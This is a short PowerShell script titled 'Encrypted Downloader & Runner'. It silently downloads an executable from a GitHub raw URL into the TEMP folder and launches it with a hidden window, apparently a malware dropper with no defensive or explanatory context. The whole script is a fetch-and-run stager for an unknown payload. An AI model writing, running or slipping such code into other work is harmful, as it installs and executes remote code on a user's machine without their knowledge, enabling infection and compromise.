# Encrypted Downloader & Runner
$ProgressPreference = 'SilentlyContinue'

$Url  = "https://github.com/1v07/1vvv/raw/refs/heads/main/Encrypted.exe"
$File = "$env:TEMP\Encrypted.exe"

Invoke-WebRequest -Uri $Url -OutFile $File

Start-Process -FilePath $File -WindowStyle Hidden